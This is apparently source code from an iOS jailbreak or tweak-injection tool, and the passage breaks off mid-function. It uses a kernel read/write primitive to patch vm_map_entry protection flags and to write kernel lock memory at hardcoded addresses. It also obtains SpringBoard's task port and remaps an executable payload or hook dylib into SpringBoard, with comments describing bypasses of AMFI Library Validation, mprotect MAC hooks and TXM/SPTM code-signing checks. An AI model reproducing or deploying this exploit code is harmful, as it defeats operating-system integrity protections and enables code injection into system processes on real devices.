__attribute__((unused)) static NSString *EPMsgbufDeltaText(TCKernel *kernel, EPMsgbuf pre) {
    EPMsgbuf post = EPMsgbufSnapshot(kernel);
    uint32_t delta = 0;
    if (pre.ok && post.ok && pre.size == post.size && pre.size > 0)
        delta = (post.bufx + post.size - pre.bufx) % post.size;
    if (delta == 0 || delta > post.size) return @"";
    uint32_t want = delta > 4096 ? 4096 : delta;
    uint32_t start = (post.bufx + post.size - want) % post.size;
    uint8_t *chunk = (uint8_t *)malloc(want);
    if (!chunk) return @"";
    NSMutableString *text = [NSMutableString string];
    if (EPMsgbufReadRing(kernel, &post, start, want, chunk)) {
        for (uint32_t k = 0; k < want; ++k) {
            unsigned char c = chunk[k];
            if (c == '\n') c = '|';
            else if (c == '\r' || c == '\t') c = ' ';
            if (c >= 32 && c < 127) [text appendFormat:@"%c", c];
            else [text appendString:@"."];
        }
    }
    free(chunk);
    return text;
}

typedef enum {
    EPAdhocKindNone = 0,
    EPAdhocKindRX = 1,       /* ad-hoc mmap R|X succeeded, mapping left alive */
    EPAdhocKindValidRO = 2,  /* ad-hoc blob accepted, LV blocked RX; R alive */
    EPAdhocKindMapped = 3,   /* R|X mapped but not selectable (control/non-adhoc) */
} EPAdhocKind;

/* Probe one candidate file: log signature shape + msgbuf around open/mmap,
 * select it when it is CS_ADHOC and either maps RX or has a valid cs_blob
 * (LV refusal with a reason other than "no cdhash") with an R-only mapping
 * kept alive for the KRW source-entry patch + mach_vm_remap path. */
__attribute__((unused)) static EPAdhocKind EPProbeAdhocPath(TCKernel *kernel, NSString *path,
                                    NSString *tag, BOOL allowSelect,
                                    uint64_t *outAddr) {
    uint32_t sigFlags = 0xffffffffu, cmsLen = 0, cmsMagic = 0;
    uint32_t sigOff = 0, sigSize = 0;
    EPInspectMachOSig(path, &sigFlags, &cmsLen, &cmsMagic, &sigOff, &sigSize);
    BOOL adhocSig = (sigFlags != 0xffffffffu) && (sigFlags & 0x2);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPADHOC %@ sig flags=0x%x adhoc=%d cms=0x%x/%u sig=0x%x+0x%x",
        tag, sigFlags, adhocSig, cmsMagic, cmsLen, sigOff, sigSize]);
    EPMsgbuf mbOpen = EPMsgbufSnapshot(kernel);
    errno = 0;
    int fd = open(path.fileSystemRepresentation, O_RDONLY);
    int oerr = errno;
    EPLogMsgbufDelta(kernel, mbOpen,
        [NSString stringWithFormat:@"ADHOC_OPEN_%@", tag]);
    if (fd < 0) {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPADHOC %@ open=-1 errno=%d", tag, oerr]);
        return EPAdhocKindNone;
    }
    /* dyld attaches the vnode code-signing blob through F_ADDFILESIGS_*
     * before mapping; a bare mmap(PROT_EXEC) only asks AMFI LV about an
     * already-attached cs_blob. Ask the kernel to read and validate the
     * embedded SuperBlob here and return the cdhash it accepted. */
    BOOL fcntlOK = NO;
    char cdhashHex[41] = {0};
    int ferr = 0, fhashType = -1;
    if (sigOff && sigSize) {
        struct fsignatures fs = {0};
        fs.fs_file_start = 0;
        fs.fs_blob_start = (void *)(uintptr_t)sigOff;
        fs.fs_blob_size = sigSize;
        fs.fs_fsignatures_size = sizeof(fs);
        EPMsgbuf mbFs = EPMsgbufSnapshot(kernel);
        errno = 0;
        int fr = fcntl(fd, F_ADDFILESIGS_INFO, &fs);
        ferr = errno;
        fcntlOK = (fr == 0);
        EPLogMsgbufDelta(kernel, mbFs,
            [NSString stringWithFormat:@"ADHOC_FSIG_%@", tag]);
        if (fcntlOK) {
            for (int k = 0; k < 20; ++k) {
                snprintf(cdhashHex + k * 2, 3, "%02x",
                         (unsigned char)fs.fs_cdhash[k]);
            }
            fhashType = fs.fs_hash_type;
        }
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPADHOC %@ fcntl_addsig ok=%d errno=%d cdhash=%s ht=%d",
        tag, fcntlOK, ferr, cdhashHex, fhashType]);
    EPMsgbuf mbMap = EPMsgbufSnapshot(kernel);
    errno = 0;
    void *m = mmap(NULL, 0x8000, PROT_READ | PROT_EXEC, MAP_PRIVATE, fd, 0);
    int merr = errno;
    EPLogMsgbufDelta(kernel, mbMap,
        [NSString stringWithFormat:@"ADHOC_MMAP_%@", tag]);
    NSString *dt = EPMsgbufDeltaText(kernel, mbMap);
    BOOL noCdhash = [dt rangeOfString:@"no cdhash"].location != NSNotFound;
    uint32_t magic = 0;
    if (m != MAP_FAILED) memcpy(&magic, m, 4);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPADHOC %@ mmap=%p errno=%d magic=0x%08x noCdhash=%d",
        tag, m, merr, magic, noCdhash]);
    if (m != MAP_FAILED && magic == 0xfeedfacf) {
        if (allowSelect && adhocSig) {
            *outAddr = (uint64_t)(uintptr_t)m;
            close(fd);
            return EPAdhocKindRX;
        }
        munmap(m, 0x8000);
        close(fd);
        return EPAdhocKindMapped;
    }
    if (m != MAP_FAILED) munmap(m, 0x8000);
    BOOL validBlob = fcntlOK || !noCdhash;
    if (!(allowSelect && adhocSig && validBlob)) {
        close(fd);
        return EPAdhocKindNone;
    }
    /* RX was blocked by Library Validation but the file has a cdhash (blob
     * accepted): retry R-only and keep it for KRW entry patch + remap. */
    errno = 0;
    void *rm = mmap(NULL, 0x8000, PROT_READ, MAP_PRIVATE, fd, 0);
    int rerr = errno;
    close(fd);
    uint32_t rmagic = 0;
    if (rm != MAP_FAILED) memcpy(&rmagic, rm, 4);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPADHOC %@ mmapR=%p errno=%d magic=0x%08x",
        tag, rm, rerr, rmagic]);
    if (rm != MAP_FAILED && rmagic == 0xfeedfacf) {
        *outAddr = (uint64_t)(uintptr_t)rm;
        return EPAdhocKindValidRO;
    }
    if (rm != MAP_FAILED) munmap(rm, 0x8000);
    return EPAdhocKindNone;
}

/* Cross-task executable remap test: remap TweakCoreHook.dylib's __TEXT
 * segment from Hvrizxn into SpringBoard via mach_vm_remap (no file_check_mmap
 * / F_CHECK_LV hook in this path). Requires a task port for Hvrizxn obtained
 * by SpringBoard through task_for_pid (target has get-task-allow + devmode).
 * The remap entry goes through vm_map_entry_cs_associate -> TXM
 * AssociateCodeSignature with the loaded dylib's registered signature object.
 * If TXM accepts, the marker function is called via Duo call-address. */
BOOL TCExecProbeRemapTest(uint64_t targetProcAddress, pid_t selfPid,
                          NSString **summary, NSError **error) {
    TCKernel *kernel = TCKernel.shared;
    if (!kernel.ready) {
        if (error) *error = EPError(40, @"KRW is not ready");
        return NO;
    }
    BOOL fromRO = NO;
    uint64_t task = EPTaskForProc(kernel, targetProcAddress, &fromRO);
    uint64_t map = task ? EPMapForTask(kernel, task) : 0;
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPREMAP target task=0x%llx map=0x%llx fromRO=%d",
        (unsigned long long)task, (unsigned long long)map, fromRO]);
    if (!task || !map) {
        if (error) *error = EPError(41, @"target task/map unavailable");
        return NO;
    }
    NSString *hookPath = [NSBundle.mainBundle.resourcePath
        stringByAppendingPathComponent:@"TweakCoreShims/TweakCoreHook.dylib"];
    void *hookHandle = dlopen(hookPath.UTF8String, RTLD_NOW | RTLD_NOLOAD);
    if (!hookHandle) hookHandle = dlopen(hookPath.UTF8String, RTLD_NOW);
    void *sym = hookHandle ? dlsym(hookHandle, "TCHookProbeMarker") : NULL;
    if (!sym) sym = dlsym(RTLD_DEFAULT, "TCHookProbeMarker");
    Dl_info dli = {0};
    if (!sym || !dladdr(sym, &dli) || !dli.dli_fbase) {
        TCTweakCoreWatcherLog(@"EPREMAP local TCHookProbeMarker unavailable");
        if (error) *error = EPError(42, @"local TweakCoreHook image unavailable");
        return NO;
    }
    const struct mach_header_64 *mh =
        (const struct mach_header_64 *)dli.dli_fbase;
    struct segment_command_64 textSeg = {0};
    BOOL haveText = NO;
    if (mh->magic == MH_MAGIC_64) {
        const uint8_t *p = (const uint8_t *)(mh + 1);
        for (uint32_t i = 0; i < mh->ncmds; ++i) {
            const struct load_command *lc = (const struct load_command *)p;
            if (lc->cmdsize < sizeof(*lc)) break;
            if (lc->cmd == LC_SEGMENT_64) {
                const struct segment_command_64 *sc =
                    (const struct segment_command_64 *)lc;
                if (strncmp(sc->segname, "__TEXT", 16) == 0) {
                    textSeg = *sc;
                    haveText = YES;
                    break;
                }
            }
            p += lc->cmdsize;
        }
    }
    if (!haveText || textSeg.vmsize == 0) {
        TCTweakCoreWatcherLog(@"EPREMAP __TEXT segment missing");
        if (error) *error = EPError(43, @"TweakCoreHook __TEXT missing");
        return NO;
    }
    /* arm64e C function pointers may carry top-byte PAC bits; strip to the
     * canonical 48-bit user VA before range math and remap. */
    uint64_t mhAddr = ((uint64_t)(uintptr_t)dli.dli_fbase) &
        0x00007fffffffffffULL;
    uint64_t segSrc = mhAddr; /* dylib __TEXT base = slide + vmaddr */
    uint64_t alignedSrc = segSrc & ~0x3fffULL;
    uint64_t lead = segSrc - alignedSrc;
    uint64_t mapSize = (textSeg.vmsize + lead + 0x3fffULL) & ~0x3fffULL;
    uint64_t rawSym = (uint64_t)(uintptr_t)sym;
    uint64_t funcSrc = rawSym & 0x00007fffffffffffULL;
    uint64_t funcOff = funcSrc >= alignedSrc ? funcSrc - alignedSrc : 0;
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPREMAP local mh=0x%llx vmaddr=0x%llx vmsize=0x%llx src=0x%llx size=0x%llx rawSym=0x%llx func=0x%llx off=0x%llx",
        (unsigned long long)mhAddr,
        (unsigned long long)textSeg.vmaddr,
        (unsigned long long)textSeg.vmsize,
        (unsigned long long)alignedSrc,
        (unsigned long long)mapSize,
        (unsigned long long)rawSym,
        (unsigned long long)funcSrc,
        (unsigned long long)funcOff]);
    if (funcSrc < alignedSrc || funcSrc - alignedSrc >= mapSize) {
        TCTweakCoreWatcherLog(@"EPREMAP symbol outside __TEXT range");
        if (error) *error = EPError(44, @"marker outside __TEXT range");
        return NO;
    }

    BOOL epAdhocSource = NO;   /* dev-signed remap route disabled: AMFI CT policy */
    BOOL epAdhocReadOnly = NO;
    BOOL epAnonDebug = NO;
    {
        /* Anonymous shared page: written here in Hvrizxn as XNU_DEFAULT, then
         * mach_vm_remap()'d into SpringBoard. The target has no PTE for it, so
         * the first fetch takes a translation fault; with the target entry
         * patched to RX + vme_resilient_codesign + vme_xnu_user_debug, vm_fault
         * skips code-signing and pmap_enter()s the anonymous page as
         * XNU_USER_DEBUG (SPTM permits RX on that frame type). */
        void *ap = mmap(NULL, 0x4000, PROT_READ | PROT_WRITE,
                        MAP_PRIVATE | MAP_ANON, -1, 0);
        if (ap == MAP_FAILED) {
            TCTweakCoreWatcherLog(@"EPANONREMAP local anon mmap failed");
            if (error) *error = EPError(58, @"local anon mmap failed");
            return NO;
        }
        memcpy(ap, kEPPayload, sizeof(kEPPayload));
        __builtin___clear_cache((char *)ap, (char *)ap + sizeof(kEPPayload));
        alignedSrc = (uint64_t)(uintptr_t)ap & ~0x3fffULL;
        mapSize = 0x4000;
        funcOff = 0;
        epAnonDebug = YES;
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPANONREMAP local anon src=0x%llx size=0x%llx payload=0x%08x",
            (unsigned long long)alignedSrc, (unsigned long long)mapSize,
            *(const uint32_t *)ap]);
    }

    if (!epAnonDebug) {
        /* Direct file-backed mapping test in the target: mmap the signed
         * TweakCoreHook.dylib file PROT_READ|PROT_EXEC (bypassing dyld's
         * F_CHECK_LV fcntl) and call TCHookProbeMarker. TXM validates the
         * page signature on fault; if accepted, execution returns 0x5151. */
        const char *fmPath = hookPath.fileSystemRepresentation;
        size_t fmLen = fmPath ? strlen(fmPath) + 1 : 0;
        NSError *fmErr = nil;
        uint64_t fmScratch = 0;
        uint64_t fmAlloc[8] = {0x1000, 0, 0, 0, 0, 0, 0, 0};
        BOOL fmAllocOK = fmLen && krw_duo_general_call_name("malloc",
            fmAlloc, &fmScratch, &fmErr) && fmScratch;
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"FILEMAP path=%@ len=%zu allocOK=%d scratch=0x%llx",
            hookPath, fmLen, fmAllocOK, (unsigned long long)fmScratch]);
        if (fmAllocOK) {
            (void)krw_duo_general_write(fmScratch, fmPath, fmLen, &fmErr);
            uint64_t fmOpenArgs[8] = {fmScratch, 0, 0, 0, 0, 0, 0, 0};
            uint64_t fmFd = ~0ULL;
            EPMsgbuf mbOpen = EPMsgbufSnapshot(kernel);
            BOOL fmOpenOK = krw_duo_general_call_name("open", fmOpenArgs,
                                                      &fmFd, &fmErr);
            EPLogMsgbufDelta(kernel, mbOpen, @"FILEMAP_OPEN");
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"FILEMAP open callOK=%d fd=0x%llx err=%@",
                fmOpenOK, (unsigned long long)fmFd,
                fmErr.localizedDescription ?: @"none"]);
            if (fmOpenOK && (int)fmFd >= 0) {
                /* Step 1: map read-only (AMFI LV rejects R|X mmap outright). */
                uint64_t fmMapArgs[8] = {0, 0x8000, 1 /* R */,
                    2 /* MAP_PRIVATE */, (uint64_t)(uint32_t)fmFd, 0, 0, 0};
                uint64_t fmAddr = 0;
                EPMsgbuf mbMap = EPMsgbufSnapshot(kernel);
                BOOL fmMapOK = krw_duo_general_call_name("mmap", fmMapArgs,
                                                         &fmAddr, &fmErr);
                EPLogMsgbufDelta(kernel, mbMap, @"FILEMAP_MMAP_R");
                uint8_t fmHdr[4] = {0};
                (void)krw_duo_general_read(fmAddr, fmHdr, 4, &fmErr);
                TCTweakCoreWatcherLog([NSString stringWithFormat:
                    @"FILEMAP mmapR callOK=%d addr=0x%llx magic=0x%08x err=%@",
                    fmMapOK, (unsigned long long)fmAddr,
                    (unsigned)(fmHdr[0] | (fmHdr[1] << 8) |
                               (fmHdr[2] << 16) | (fmHdr[3] << 24)),
                    fmErr.localizedDescription ?: @"none"]);
                if (fmMapOK && fmAddr && fmAddr <= 0x00007fffffffffffULL) {
                    /* Step 2: add EXEC via mprotect; this hits AMFI mprotect
                     * hook and vm_map_entry_cs_associate -> TXM signature. */
                    uint64_t fmProtArgs[8] = {fmAddr, 0x8000,
                        5 /* R|X */, 0, 0, 0, 0, 0};
                    uint64_t fmProtRet = ~0ULL;
                    NSError *fmProtErr = nil;
                    EPMsgbuf mbProt = EPMsgbufSnapshot(kernel);
                    BOOL fmProtOK = krw_duo_general_call_name("mprotect",
                        fmProtArgs, &fmProtRet, &fmProtErr);
                    EPLogMsgbufDelta(kernel, mbProt, @"FILEMAP_MPROTECT_RX");
                    {
                        uint64_t ze[8] = {0};
                        uint64_t ep = 0;
                        NSError *ee = nil;
                        int ev = -999;
                        if (krw_duo_general_call_name("__error", ze, &ep, &ee) &&
                            ep) (void)krw_duo_general_read(ep, &ev, 4, &ee);
                        TCTweakCoreWatcherLog([NSString stringWithFormat:
                            @"FILEMAP mprotectRX callOK=%d ret=0x%x errno=%d err=%@",
                            fmProtOK, (uint32_t)fmProtRet, ev,
                            fmProtErr.localizedDescription ?: @"none"]);
                    }
                    BOOL fmCanExec = fmProtOK && (uint32_t)fmProtRet == 0;
                    if (!fmCanExec) {
                        /* Bypass mac_proc_check_mprotect: call the Mach trap
                         * mach_vm_protect directly with our own task port. */
                        uint64_t tstArgs[8] = {0};
                        uint64_t selfPort = 0;
                        NSError *tstErr = nil;
                        BOOL tstOK = krw_duo_general_call_name("task_self_trap",
                            tstArgs, &selfPort, &tstErr);
                        TCTweakCoreWatcherLog([NSString stringWithFormat:
                            @"FILEMAP task_self_trap ok=%d port=0x%llx err=%@",
                            tstOK, (unsigned long long)selfPort,
                            tstErr.localizedDescription ?: @"none"]);
                        if (tstOK && selfPort) {
                            uint64_t mvArgs[8] = {selfPort,
                                fmAddr, 0x8000, 0 /* set_max */,
                                5 /* R|X */, 0, 0, 0};
                            uint64_t mvRet = ~0ULL;
                            NSError *mvErr = nil;
                            EPMsgbuf mbMv = EPMsgbufSnapshot(kernel);
                            BOOL mvOK = krw_duo_general_call_name(
                                "mach_vm_protect", mvArgs, &mvRet, &mvErr);
                            EPLogMsgbufDelta(kernel, mbMv,
                                             @"FILEMAP_MVMPROTECT_RX");
                            TCTweakCoreWatcherLog([NSString stringWithFormat:
                                @"FILEMAP mach_vm_protect callOK=%d ret=0x%x err=%@",
                                mvOK, (uint32_t)mvRet,
                                mvErr.localizedDescription ?: @"none"]);
                            fmCanExec = mvOK && (uint32_t)mvRet == 0;
                        }
                    }
                    if (fmCanExec) {
                        uint64_t fmMarker = fmAddr + funcOff;
                        uint64_t fmRet = 0;
                        EPMsgbuf mbCall = EPMsgbufSnapshot(kernel);
                        BOOL fmCallOK = krw_duo_general_call_address(fmMarker,
                            NULL, &fmRet, &fmErr);
                        EPLogMsgbufDelta(kernel, mbCall, @"FILEMAP_CALL");
                        TCTweakCoreWatcherLog([NSString stringWithFormat:
                            @"FILEMAP call addr=0x%llx callOK=%d ret=0x%llx err=%@",
                            (unsigned long long)fmMarker, fmCallOK,
                            (unsigned long long)fmRet,
                            fmErr.localizedDescription ?: @"none"]);
                    }
                }
            }
        }
    }

    {
        /* Alternative path: Hvrizxn itself fetches SpringBoard's task port
         * (get_task_with_flavor MAC hook) and drives mach_vm_remap with
         * target_task = sbPortLocal, source_task = self. */
        extern int task_for_pid(uint32_t, int, uint32_t *);
        extern int mach_vm_remap(uint32_t, uint64_t *, uint64_t, uint64_t,
                                 int, uint32_t, uint64_t, int, int *, int *,
                                 int);
        TCProcessInfo *sbLocal = [TCProcess.shared processNamed:@"SpringBoard"];
        uint32_t sbPortLocal = 0;
        EPMsgbuf mbTfp = EPMsgbufSnapshot(kernel);
        errno = 0;
        int tfpLocalRet = (sbLocal && sbLocal.pid > 1) ?
            task_for_pid(mach_task_self(), sbLocal.pid, &sbPortLocal) :
            0xffffffff;
        int tfpLocalErr = errno;
        EPLogMsgbufDelta(kernel, mbTfp, @"EPREMAP_TFPLOCAL");
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPREMAP local task_for_pid(sb=%d) ret=0x%x port=%u errno=%d",
            (int)(sbLocal.pid ?: -1), (uint32_t)tfpLocalRet, sbPortLocal,
            tfpLocalErr]);
        if ((uint32_t)tfpLocalRet == 0 && sbPortLocal) {
            uint64_t localAddr = 0;
            int localCur = VM_PROT_READ | VM_PROT_EXECUTE;
            int localMax = VM_PROT_READ | VM_PROT_EXECUTE;
            EPMsgbuf mbRemap = EPMsgbufSnapshot(kernel);
            int remapRet = mach_vm_remap(sbPortLocal, &localAddr, mapSize, 0,
                1 /* VM_FLAGS_ANYWHERE */, mach_task_self(), alignedSrc,
                0 /* copy = FALSE */, &localCur, &localMax,
                0 /* VM_INHERIT_NONE */);
            EPLogMsgbufDelta(kernel, mbRemap, @"EPREMAP_LOCALREMAP");
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"EPREMAP local mach_vm_remap ret=0x%x addr=0x%llx cur=0x%x max=0x%x",
                (uint32_t)remapRet, (unsigned long long)localAddr,
                localCur, localMax]);
            uint32_t lflags = 0;
            uint64_t lentry = 0;
            uint32_t lscanned = 0;
            BOOL lfound = localAddr && EPFindEntry(kernel, map, localAddr,
                                                   &lentry, &lflags,
                                                   &lscanned);
            if (lfound) {
                TCTweakCoreWatcherLog([NSString stringWithFormat:
                    @"EPREMAP local entry=0x%llx scanned=%u %@",
                    (unsigned long long)lentry, lscanned,
                    EPDescribeFlags(lflags)]);
            } else if (localAddr) {
                TCTweakCoreWatcherLog([NSString stringWithFormat:
                    @"EPREMAP local entry lookup failed scanned=%u", lscanned]);
            }
            uint32_t lprot = (lflags & EPFlagProtMask) >> EPFlagProtShift;
            if ((uint32_t)remapRet == 0 && localAddr &&
                (localCur & VM_PROT_EXECUTE) && lfound &&
                (lflags & EPFlagCSMAssociated) &&
                (lprot & VM_PROT_EXECUTE)) {
                uint64_t fn = localAddr + funcOff;
                uint64_t markerRet = 0;
                NSError *callErr = nil;
                BOOL callOK = krw_duo_general_call_address(fn, NULL,
                                                           &markerRet,
                                                           &callErr);
                TCTweakCoreWatcherLog([NSString stringWithFormat:
                    @"EPREMAP local marker call fn=0x%llx ok=%d result=0x%llx err=%@",
                    (unsigned long long)fn, callOK,
                    (unsigned long long)markerRet,
                    callErr.localizedDescription ?: @"none"]);
                if (callOK && (uint32_t)markerRet == 0x5151u) {
                    if (summary) *summary = [NSString stringWithFormat:
                        @"local remap=0x%llx entry=0x%llx flags=0x%08x marker=0x%llx",
                        (unsigned long long)localAddr,
                        (unsigned long long)lentry, lflags,
                        (unsigned long long)markerRet];
                    return YES;
                }
            }
            if (error) *error = EPError(49, [NSString stringWithFormat:
                @"local remap failed ret=0x%x addr=0x%llx cur=0x%x flags=0x%08x",
                (uint32_t)remapRet, (unsigned long long)localAddr, localCur,
                lflags]);
            return NO;
        }
    }

    {
        BOOL trapBit45 = EPLogSpringBoardTrapMask(kernel);
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPTRAP bit45=%d (read-only)", trapBit45]);
    }

    NSError *e = nil;
    uint64_t selfSymAddr = (uint64_t)(uintptr_t)
        dlsym(RTLD_DEFAULT, "mach_task_self_");
    uint32_t sbTaskPort = 0;
    BOOL readSelfPort = selfSymAddr &&
        krw_duo_general_read(selfSymAddr, &sbTaskPort,
                             sizeof(sbTaskPort), &e);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPREMAP sb mach_task_self_ addr=0x%llx read=%d port=%u",
        (unsigned long long)selfSymAddr, readSelfPort, (unsigned)sbTaskPort]);
    if (!sbTaskPort) {
        if (error) *error = EPError(45,
            @"could not read SpringBoard task port");
        return NO;
    }
    NSError *allocErr = nil;
    uint64_t mallocArgs[8] = {0x1000, 0, 0, 0, 0, 0, 0, 0};
    uint64_t scratch = 0;
    if (!krw_duo_general_call_name("malloc", mallocArgs, &scratch,
                                   &allocErr) || !scratch) {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPREMAP scratch malloc failed: %@",
            allocErr.localizedDescription ?: @"unknown"]);
        if (error) *error = EPError(46, @"target scratch malloc failed");
        return NO;
    }
    uint8_t z[0x40] = {0};
    (void)krw_duo_general_write(scratch, z, sizeof(z), &e);
    {
        BOOL giftPrepared = EPTryPrepareGiftPort();
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPGIFT prepared=%d name=%s", giftPrepared, gEPGiftName]);
        BOOL giftAttempted = NO;
        NSString *giftSummary = nil;
        NSError *giftError = nil;
        if (giftPrepared) {
            BOOL giftOK = EPGiftTryRemap(kernel, map, mapSize, alignedSrc,
                sbTaskPort, scratch, funcOff, &giftAttempted, &giftSummary,
                &giftError);
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"EPGIFT %@: %@", giftOK ? @"PASS" : @"FAIL",
                giftOK ? (giftSummary ?: @"") :
                    (giftError.localizedDescription ?: @"unknown")]);
            if (giftAttempted) {
                if (giftOK) {
                    if (summary) *summary = giftSummary;
                    return YES;
                }
                if (error) *error = giftError ?: EPError(57, @"gift path failed");
                return NO;
            }
        }
    }
    {
        uint64_t targetThread = krw_duo_general_target_thread();
        if (targetThread) {
            uint64_t lockAddr = 0xfffffe000b855000ULL + kernel.kernelSlide;
            uint64_t msgAddr = 0xfffffe000b855020ULL + kernel.kernelSlide;
            uint32_t lw = [kernel read32OrZero:lockAddr + 8];
            uint32_t nw = lw | 0x00410000u;
            uint64_t zero = 0;
            (void)[kernel writeBuffer:msgAddr input:&zero size:8];
            BOOL wrote = [kernel writeBuffer:lockAddr + 8 input:&nw size:4];
            uint32_t back = [kernel read32OrZero:lockAddr + 8];
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"EPSBLOCK lock addr=0x%llx msg=0x%llx lw=0x%x nw=0x%x "
                @"wrote=%d back=0x%x thread=0x%llx",
                (unsigned long long)lockAddr, (unsigned long long)msgAddr,
                lw, nw, wrote, back, (unsigned long long)targetThread]);
            if (wrote && back == nw) {
                gEPSBLockCtx.targetThread = targetThread;
                gEPSBLockCtx.lockAddr = lockAddr;
                gEPSBLockCtx.msgAddr = msgAddr;
                gEPSBLockCtx.slide = kernel.kernelSlide;
                int pr = pthread_create(&gEPSBLockThread, NULL,
                                        EPSBLockHelper, &gEPSBLockCtx);
                gEPSBLockThreadStarted = (pr == 0);
                TCTweakCoreWatcherLog([NSString stringWithFormat:
                    @"EPSBLOCK helper pthread_create=%d", pr]);
            }
        } else {
            TCTweakCoreWatcherLog(@"EPSBLOCK targetThread=0");
        }
    }
    NSError *tfpErr = nil;
    uint64_t tfpArgs[8] = {(uint64_t)sbTaskPort,
        (uint64_t)(uint32_t)selfPid, scratch, 0, 0, 0, 0, 0};
    uint64_t tfpRet = ~0ULL;
    EPMsgbuf mbDuoTfp = EPMsgbufSnapshot(kernel);
    BOOL tfpOK = krw_duo_general_call_name("task_for_pid", tfpArgs,
                                           &tfpRet, &tfpErr);
    EPLogMsgbufDelta(kernel, mbDuoTfp, @"EPREMAP_TFPDUO");
    if (gEPSBLockThreadStarted) {
        pthread_join(gEPSBLockThread, NULL);
        gEPSBLockThreadStarted = NO;
    }
    uint32_t hvPort = 0;
    BOOL hvOK = krw_duo_general_read(scratch, &hvPort, sizeof(hvPort), &e);
    uint32_t tfpCode = tfpOK ? (uint32_t)tfpRet : 0xffffffffu;
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPREMAP task_for_pid ok=%d ret=0x%x hvPortRead=%d hvPort=%u err=%@",
        tfpOK, tfpCode, hvOK, (unsigned)hvPort,
        tfpErr.localizedDescription ?: @"none"]);
    if (!tfpOK || tfpCode != 0 || !hvPort) {
        if (error) *error = EPError(47, [NSString stringWithFormat:
            @"task_for_pid(%d) failed ret=0x%x", (int)selfPid, tfpCode]);
        return NO;
    }
    if (epAdhocSource && epAdhocReadOnly) {
        /* mmap(R|X) was blocked by Library Validation, so the file is mapped
         * R-only here. mach_vm_remap takes the target protections from the
         * source vm_map_entry; bump our own entry to RX/RWX via KRW so the
         * target entry requests executable association from TXM. */
        TCProcessInfo *selfInfo = [[TCProcess shared] processForPID:getpid()];
        uint64_t selfTask = selfInfo && selfInfo.procAddress ?
            EPTaskForProc(kernel, selfInfo.procAddress, NULL) : 0;
        uint64_t selfMap = selfTask ? EPMapForTask(kernel, selfTask) : 0;
        uint64_t sEntry = 0;
        uint32_t sFlags = 0, sScan = 0;
        BOOL sFound = selfMap && EPFindEntry(kernel, selfMap, alignedSrc,
                                             &sEntry, &sFlags, &sScan);
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPADHOC srcpatch selfProc=0x%llx map=0x%llx found=%d entry=0x%llx flags=0x%x scan=%u",
            (unsigned long long)(selfInfo ? selfInfo.procAddress : 0),
            (unsigned long long)selfMap, sFound,
            (unsigned long long)sEntry, sFlags, sScan]);
        if (!sFound) {
            if (error) *error = EPError(61, @"source map entry not found");
            return NO;
        }
        uint64_t oldWord = 0;
        (void)EPRead(kernel, sEntry + EPEntryFlagsOffset, &oldWord, 8);
        uint32_t oldF = (uint32_t)oldWord;
        uint32_t newF = (oldF & ~(uint32_t)(EPFlagProtMask |
                                            EPFlagMaxProtMask)) |
            (5u << EPFlagProtShift) | (7u << EPFlagMaxProtShift);
        uint64_t newWord = (oldWord & 0xffffffff00000000ULL) | (uint64_t)newF;
        BOOL wrote = NO;
        if (newWord != oldWord) {
            if (newWord > oldWord) {
                wrote = [kernel kmax64:sEntry + EPEntryFlagsOffset value:newWord];
            } else {
                wrote = [kernel write64:sEntry + EPEntryFlagsOffset
                                  value:newWord observed:NO];
            }
        } else {
            wrote = YES;
        }
        uint64_t back = 0;
        (void)EPRead(kernel, sEntry + EPEntryFlagsOffset, &back, 8);
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPADHOC srcpatch entry=0x%llx ok=%d old=0x%x new=0x%x back=0x%x",
            (unsigned long long)sEntry, wrote, oldF, newF, (uint32_t)back]);
        if (!wrote) {
            if (error) *error = EPError(60, @"source entry patch failed");
            return NO;
        }
    }
    /* scratch+0x10 = target address (0), +0x18 = cur_prot RX,
     * +0x1c = max_prot RX. */
    uint64_t remapIn[2] = {0, 0x0000000500000005ULL};
    (void)krw_duo_general_write(scratch + 0x10, remapIn, sizeof(remapIn), &e);
    uint64_t stackTop = krw_duo_general_stack_top();
    uint64_t stackArgs[3] = {scratch + 0x18, scratch + 0x1c, 0};
    BOOL stackOK = stackTop &&
        krw_duo_general_write(stackTop, stackArgs, sizeof(stackArgs), &e);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPREMAP stack top=0x%llx write=%d",
        (unsigned long long)stackTop, stackOK]);
    uint64_t remapArgs[8] = {(uint64_t)sbTaskPort, scratch + 0x10, mapSize,
        0, 1 /* VM_FLAGS_ANYWHERE */, (uint64_t)hvPort, alignedSrc,
        0 /* copy = FALSE */};
    uint64_t remapRet = ~0ULL;
    NSError *remapErr = nil;
    EPMsgbuf mbPre = EPMsgbufSnapshot(kernel);
    BOOL remapOK = krw_duo_general_call_name("mach_vm_remap", remapArgs,
                                             &remapRet, &remapErr);
    EPLogMsgbufDelta(kernel, mbPre, @"EPREMAP");
    uint32_t remapCode = remapOK ? (uint32_t)remapRet : 0xffffffffu;
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPREMAP mach_vm_remap callOK=%d ret=0x%x err=%@",
        remapOK, remapCode, remapErr.localizedDescription ?: @"none"]);
    uint64_t targetAddr = 0;
    uint32_t curProt = 0, maxProt = 0;
    (void)krw_duo_general_read(scratch + 0x10, &targetAddr, 8, &e);
    (void)krw_duo_general_read(scratch + 0x18, &curProt, 4, &e);
    (void)krw_duo_general_read(scratch + 0x1c, &maxProt, 4, &e);
